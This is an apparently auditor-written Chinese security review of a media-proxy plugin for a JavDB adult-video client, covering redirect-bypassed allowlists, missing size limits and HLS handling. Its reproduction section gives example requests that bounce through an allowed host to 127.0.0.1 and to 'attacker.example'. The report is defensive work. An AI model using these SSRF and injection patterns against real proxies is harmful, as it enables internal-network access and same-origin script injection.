# dsh-jav 插件独立审查报告

- 审查对象：`D:\chrome下载\AvPlay-2.2.0\dsh-jav-plugin`
- 审查时点：2026-11-04 12:30（Asia/Shanghai）
- 文件指纹（本次审查依据）：
  - `index.js` sha256 `bb213e916f541e333015b5eb2672cb2e113292188e3d2cf6c6e6aa3e8dbfdd79`
  - `client.js` sha256 `9241c05dd9c1777075cead2a748de4e365a86b662c0052034479838018d010c8`
  - `package.json` sha256 `fa3cdbeeaeb1fdb25c7c6cd5db4236906830abc0d523381b19c821d9d0c32fbe`
- 说明：审查期间发现 `index.js` 曾被并发修改（12:26 增加流地址白名单与 `content-range` 透传）。本报告以当前指纹为准；如文件继续变动，行号和结论需要复核。

## 结论摘要

**未发现必现的 P0 白屏或确定性无限循环**。CLI 语法检查、Host 处理函数单测、Client 模块装载与 slot 注册检查均通过；插件的 bundle 行已在 `desktop` profile 中处于 `active`。

但发现 **2 个高优先级安全问题**（代理重定向绕过白名单并把上游内容以 DSH 同源返回）、**1 个中高优先级可用性问题**（代理响应无大小上限，可能打爆 Host 内存）、以及若干中低优先级的请求失败、播放兼容、持久化损坏导致白屏的风险。建议修复后再对外发布。

| 级别 | 数量 | 结论 |
|---|---:|---|
| P0 阻断（必现白屏/不可用） | 0 | 未发现 |
| P1 高（安全/稳定性） | 2 | 代理白名单可被重定向绕过并造成同源内容注入；代理无响应大小上限 |
| P2 中（请求失败/边界白屏） | 5 | 请求超时偏短、详情缓存临时播放 URL、HLS m3u8/相对路径处理、localStorage 形状未校验、外部链接 scheme 未校验 |
| P3 低（体验/维护） | 6 | 首页重复请求、搜索加载更多竞态、HLS 失败缓存、预热隐私、i18n 硬编码、死代码/规格差距 |

---

## P1 高优先级

### P1-1 图片/流代理：初始白名单可被重定向绕过，上游 HTML 以 DSH 同源返回（安全）

**位置**
- 图片代理：`dsh-jav-plugin/index.js:489-525`
- 流代理：`dsh-jav-plugin/index.js:527-542`（`isAllowedStreamHost`）、`dsh-jav-plugin/index.js:553-618`
- 代码事实：两处均为 `fetch(..., { redirect: 'follow' })`（图片 `:510`，流 `:576`），只校验**初始 URL 的 hostname**，没有校验重定向后的 `response.url`。

**问题**
1. 只要任一白名单域名存在开放重定向（或攻击者能控制其中某个子域/CDN 路径），请求即可被重定向到 `127.0.0.1`、内网地址或攻击者域名。`handleStream` 已增加 `isAllowedStreamHost`，但 `redirect: 'follow'` 使该白名单只约束第一跳，防护不完整。
2. 两条代理都直接透传上游 `content-type`：图片代理 `:515-517`，流代理 `:604-614`。如果上游返回 `text/html`（Cloudflare 拦截页、错误页、或重定向到攻击者页面），浏览器会在 `http://127.0.0.1:5605/plugins/dsh-jav/image?...`（或 `/stream?...`）的 **DSH 同源**下渲染并执行该 HTML/脚本，形成同源内容注入；这比普通跨域 XSS 严重，因为脚本可以读取同源 DSH API、触发会话操作。
3. `handleStream` 接受任意 `url` 查询参数（虽然当前有 host 白名单），仍可被用作“认证后 SSRF 跳板”；`handleImage` 的 `isAllowedImageHost` 只覆盖少数主机，但一旦允许的主机可重定向，白名单即失效。

**证据/复现思路**
```text
GET /plugins/dsh-jav/image?url=https://<allowed-host>/redirect?to=http://127.0.0.1:<port>/...
GET /plugins/dsh-jav/stream?url=https://<allowed-host>/redirect?to=https://attacker.example/x.html
```
若 `requestRejection` 放行浏览器请求，返回体的 Content-Type 就来自重定向后的站点。

**修复建议**
- 两处都改为 `redirect: 'manual'`；逐跳校验 Location 的协议、hostname、端口和最终 IP（拒绝 loopback/private/link-local/metadata 网段），最多跳 3 次。
- 图片只接受 `image/jpeg`、`image/png`、`image/webp`、`image/avif` 等明确类型；拒绝 `text/html`、`image/svg+xml`（或单独沙箱处理 SVG）；统一加 `X-Content-Type-Options: nosniff`。
- 流代理只接受媒体类型（`application/vnd.apple.mpegurl`、`video/*`、`audio/*`、`application/octet-stream` 中明确白名单的扩展），对 m3u8 校验首行 `#EXTM3U`，HTML 响应直接 502。
- 对允许域名做 DNS 解析后的 IP 复核，防止 DNS rebinding；把 host 白名单做成常量并限制端口 80/443。

### P1-2 代理与 JSON 请求无响应大小上限，`MAX_BODY_BYTES` 未使用（稳定性/DoS）

**位置**
- `dsh-jav-plugin/index.js:36` 定义 `MAX_BODY_BYTES = 2 * 1024 * 1024`，全文件没有引用（`grep` 只有定义行）。
- `fetchJsonOnce`：`index.js:138` `await response.text()`，不检查响应长度。
- 图片代理：`index.js:514` `Buffer.from(await response.arrayBuffer())`。
- 流代理：`index.js:586` `await response.text()`（m3u8）、`index.js:604` `Buffer.from(await response.arrayBuffer())`（媒体分片）。

**问题**
- 每个视频分片、图片或异常大的 JSON 都会完整读入 Node 进程内存；HLS 播放器会并发请求多个分片，恶意/异常上游或无限响应可导致 DSH Host OOM，影响所有会话，而不是仅此插件。
- 代理路由没有并发限制或背压；`MAX_BODY_BYTES` 说明作者原本打算限制但漏用了。

**修复建议**
- JSON：先检查 `content-length`，再使用流式读取并在超过 2 MB 时 `controller.abort()`；错误信息不应把整个 body 带出。
- 图片：上限建议 10–20 MB，超过返回 413；媒体分片：上限 64–128 MB，或直接 `response.body` 管道到 `res`，不要 `arrayBuffer()`。
- 增加单 IP/单会话并发上限和超时（当前图片 20s，流 60s）。

---

## P2 中优先级

### P2-1 JavDB 默认超时 45s 低于文档实测的慢响应，首页/搜索易失败

**位置**：`index.js:160-176`，默认 `options.timeoutMs ?? 45000`；`handleLatest`（`:302-320`）和 `handleSearch`（`:322-335`）未覆盖该值。

**依据**：`docs/javdb-api.md:507-525` 记录 `/api/v1/movies/latest` 正常 1.8–12s、个别 50.4s，建议连接/读超时 120s、重试 2–3 次、指数退避 2s/4s。当前 45s 会在 50.4s 的慢响应上先 abort，然后每轮重试仍可能超时；3 次尝试总等待可达约 136.7s，用户仍看到失败。

**建议**：默认 120000ms，允许每个接口覆盖；只对网络/TLS/超时重试，不要对 `ParameterInvalid`/404 重试；退避改为文档建议的 2s/4s。

### P2-2 详情缓存包含了会过期的 `preview_video_url`

**位置**：`index.js:337-344` 将整个 `normalizeDetail` 结果缓存 10 分钟，其中 `previewVideoUrl` 来自 `index.js:248`；`docs/javdb-api.md:137` 明确 `preview_video_url` 是带 `sign`/`t` 的临时 m3u8，`docs/javdb-api.md:531` 要求“**不缓存**”。

**问题**：用户打开缓存中的详情后播放预告片，URL 可能已过期，表现为 `playerError`；刷新详情因缓存命中仍拿到同一个过期 URL，需要等 10 分钟缓存过期。属于可复现的“播放请求失败”。

**建议**：详情缓存拆成两部分：基础详情缓存 10 分钟，`previewVideoUrl` 不进入缓存；或详情缓存只保留 30–60 秒并每次播放前重新请求详情。若 JavDB 没有单独 preview 端点，可每次打开播放器时绕过详情缓存请求一次详情。

### P2-3 HLS m3u8 重写：HTML 错误页被当播放列表、相对地址使用错误 base

**位置**：`index.js:583-602`。

**问题**
1. 判断只看 `pathname.endsWith('.m3u8') || contentType.includes('mpegurl')`。Cloudflare/上游返回 `text/html` 但 URL 以 `.m3u8` 结尾时，会把 HTML 逐行改写后返回 `application/vnd.apple.mpegurl`，hls.js 只报通用错误，用户看不到真实原因。参考同目录体系的 `dsh-videom` 在 `vendor/remote.js` 中明确检查 `text.trimStart().startsWith('<')` 并返回 502。
2. `proxiedSegment(parsed, trimmed)` 用的是**原始请求 URL**作为 base，不是重定向后的 `response.url`。如果 m3u8 被 302 到另一个目录，后续相对分片会 404。
3. `URI="..."` 的 `data:`/`blob:` 也会被包装成 `/stream?url=...`，`handleStream` 会以 403 拒绝，导致密钥/初始化段失败。

**建议**：读取 `response.url` 作为 base；校验首行 `#EXTM3U`；HTML 响应直接 502；只代理 http/https URI，跳过/透传 `data:`、`blob:` 等内联 URI；为 playlist 设置合理的最大文本长度。

### P2-4 `localStorage` 持久化值形状未校验，可能触发渲染期异常（白屏风险）

**位置**：`client.js:562-578`（`safeStorageGet` 只做 `JSON.parse`，不校验类型）；初始化 `client.js:1312-1314`；使用处 `client.js:889`、`1007`、`1335`、`1366`、`1509`、`1621`。

**问题**：如果 `dsh-jav:favorites`、`dsh-jav:history` 或 `dsh-jav:search-history` 被写成 `{}`、`"null"`、字符串或包含 `null` 元素的数组（旧版本升级、用户手工修改、同源其他脚本误写），`favorites.some(...)`/`history.filter(...)`/`searchHistory.map(...)` 会在渲染或点击时抛 `TypeError`，整个面板没有 error boundary，表现为白屏。

**建议**：`safeStorageGetArray(key)` 内部用 `Array.isArray` 校验，过滤掉没有 `id` 的对象，非法值回退 `[]`；对 `favorites`/`history` 的每个条目做浅校验；组件外层加 ErrorBoundary（至少显示错误而不是白屏）。

### P2-5 `openExternal` 未校验外部链接 scheme，`pikpakUrl` 可被上游控制

**位置**：`client.js:1023-1029`（`window.open`），`client.js:1150`（`magnet.pikpakUrl` 直接传入）。

**问题**：`pikpak_url` 来自 JavDB 响应；若上游被污染或返回 `javascript:...`、`data:text/html,...`，`window.open(url, '_blank', 'noopener,noreferrer')` 存在在页面上下文执行脚本/打开伪造页面的风险。`previewVideoUrl` 也是上游字段，最终进入 Host 的 `/stream` 代理，可放大 P1-1 的 SSRF 面。

**建议**：封装 `safeOpenExternal(url)`：`new URL` 解析，只允许 `https:`（必要时 `http:`），拒绝凭据、非标准 port；`previewVideoUrl` 也在 Host 端按 `isAllowedStreamHost` 校验，不要只在客户端使用。

---

## P3 低优先级 / 非阻断

### P3-1 首页入口重复请求
`client.js:1374-1377` 在 `tab === 'home'` 时 `setHomeTick(v+1)`，而 `latestState`/`rankingHomeState`（`client.js:1408-1415`）的 deps 已包含 `tab` 和 `homeTick`。每次切回首页会先因 `tab` 变化发一轮，再因 `homeTick` 变化发第二轮；服务端缓存可能吸收，但冷缓存时会重复两倍请求，且与 `handleLatest` 的 45s 超时叠加。
**建议**：移除 `setHomeTick`，用 `refresh` 回调或 `homeEpoch` 只在手动刷新时递增。

### P3-2 搜索“加载更多”存在旧关键词回填竞态
`client.js:1378-1406` 的搜索 effect 有 `alive` 保护；但 `loadMoreSearch`（`client.js:1445-1457`）没有请求代次/AbortController。若用户在 A 关键词的加载更多请求未返回时切到 B 关键词，A 的第 2 页结果会追加到 B 的结果列表。
**建议**：为每个搜索请求记录自增 `searchGeneration`，回调里比对当前 generation 再 `setSearchResults`；或使用 `AbortController` 取消旧请求。

### P3-3 HLS 脚本失败被永久缓存
`client.js:637-652` 把 Promise 存到 `window.__dshJavHlsPromise`；`script.onerror` 时 reject，但之后所有播放器调用都复用这个 rejected Promise，瞬时网络错误会让 HLS 播放器在本次页面生命周期内永久不可用。建议失败时 `delete window.__dshJavHlsPromise` 并允许重试；同时给 `<script>` 加超时清理。

### P3-4 插件启动自动预热成人站点
`index.js:754-770` 在插件 `apply` 后 4 秒自动请求 `handleLatest`/`handleRankings`。如果用户从不打开 JAV 面板，DSH 启动仍会向 JavDB 发起两次外网请求；属于隐私/网络副作用，也可能在校验/防火墙环境产生报错日志。建议改为首次打开面板时预热，或至少延迟到面板可见。

### P3-5 状态页“连接状态”并不检查 JavDB
`index.js:648-654` 的 `/api/health` 只返回本地 provider、base、时间和 `cache.size`，从不向上游发请求；`client.js:1272` 只要 HTTP 200 就显示“已连接”，即使 JavDB 完全不可达。建议健康检查做一次轻量/可配置的上游探测，或在 UI 上改为“本地服务已启动”。

### P3-6 i18n 与规格差距（非阻断）
- 英文界面仍有硬编码中文：`client.js:546` `'小时/分'`，`:1144` `'中字'`，`:1167` 匿名，`:1183-1185` 制作商/导演/系列。
- `client.js:1092` 打开 `https://javdb.com/v/...`，而文档 share 链接为 `javdb580.com`，可能打不开。
- 相对 `docs/avplay-spec.md`：实现是“侧边栏 + 简化列表/详情”，缺少首页四 Tab（足迹/推荐/排行榜/热评）、5 个快捷入口、横向分页/广告位/关注、演员详情页、相关清单与在线播放 BottomSheet、筛选与分页等 P0 项（`docs/avplay-spec.md:823-837`）。这是产品完整度差距，不影响插件启动，但“复刻版”的验收清单无法全部勾选。
- `handleHome`（`index.js:429-439`）没有被 client 调用；`handleTags` 没有 UI；`useDelayedFlag`、`setDetailData`、`detailSeed`、`history` 等为死代码/未使用属性。可后续清理。

---

## 已检查通过项

| 项目 | 结果 |
|---|---|
| `node --check index.js` | 通过 |
| `node --check client.js` | 通过 |
| `makeSignature()` 格式与 MD5 复算 | 通过（`{10位秒级时间戳}.lpw6vgqzsp.{32位md5}`） |
| `normalizeMovie`（docs/javdb-samples/01_latest.json） | 通过 |
| `normalizeDetail`（docs/javdb-samples/03_detail.json） | 通过 |
| `handleLatest` + 缓存命中 | 通过（stub fetch） |
| 并发单飞（同 key 两个并发只发一次请求） | 通过 |
| `handleDetail` + 缺少 id 抛错 + `success=0` 错误包络 + 分页 clamp | 通过（共 16 项断言，当前版本复核 7 项核心断言） |
| Client 模块工厂装载 | 通过（伪造 `window.__ModuleLoader__`，`captured.id === 'dsh-jav'`） |
| Client `apply()` 注册 | 通过：`sidebar.panellist id='jav' order=22`、`main key='jav'`、`inject=['slots','locale']` |
| `plugin_manager` 检查 | `include:dsh-jav` enabled / fiberPhase `active` |
| 路由注册 | `/plugins/dsh-jav/api/health` 与 `/image` 未带认证时返回 401，说明路由已注册且 `requestRejection` 生效 |
| Manifest / 资源 | `dsh.bundle.patch`、`dsh.client.platform/immediately/inject`、`exports`、`files`、locale `meta`、`icon.svg`（有效 SVG，971 bytes）、`assets/hls.min.js`（413,952 bytes）均存在且格式合理 |

## 验证限制

1. **JavDB 实网不可用**：本环境 `fetch` 到 `jdforrepam.com` 在 33.6s 后返回 `fetch failed`；`curl --max-time 35` 连接超时（HTTP 000）。因此真实接口响应、真实 `preview_video_url` 播放、慢请求超时行为未能端到端验证；上述 Host 单测全部使用 `docs/javdb-samples` 和 stub fetch。
2. **Client Slot 实机未检查**：`cordis_inspect_query` 的 Client `Slots.listSubTree`/`Theme.listTokens` 连续 10s 超时（当前浏览器页未返回有效响应），无法确认实际渲染的 slot props、主题 token 和视觉效果；仅完成模块装载 + slot 注册的静态/模拟验证。slot 注册已在 `plugin_manager` 中确认 active（`sidebar.panellist id=jav`、`main key=jav` 由任务背景提供）。
3. 本报告没有修改 `dsh-jav-plugin/` 下任何文件。

## 建议修复顺序

1. **先修 P1-1/P1-2**：代理重定向白名单、Content-Type 限制、响应大小上限/流式传输。这两项决定插件能否安全地在 DSH 内长期运行。
2. **再修 P2-1/P2-2/P2-3**：超时、临时播放 URL、HLS 播放兼容；这些直接影响“打开首页/详情/预告片”是否成功。
3. **最后修 P2-4/P2-5 + P3**：持久化校验、外链 scheme、重复请求/竞态/i18n。
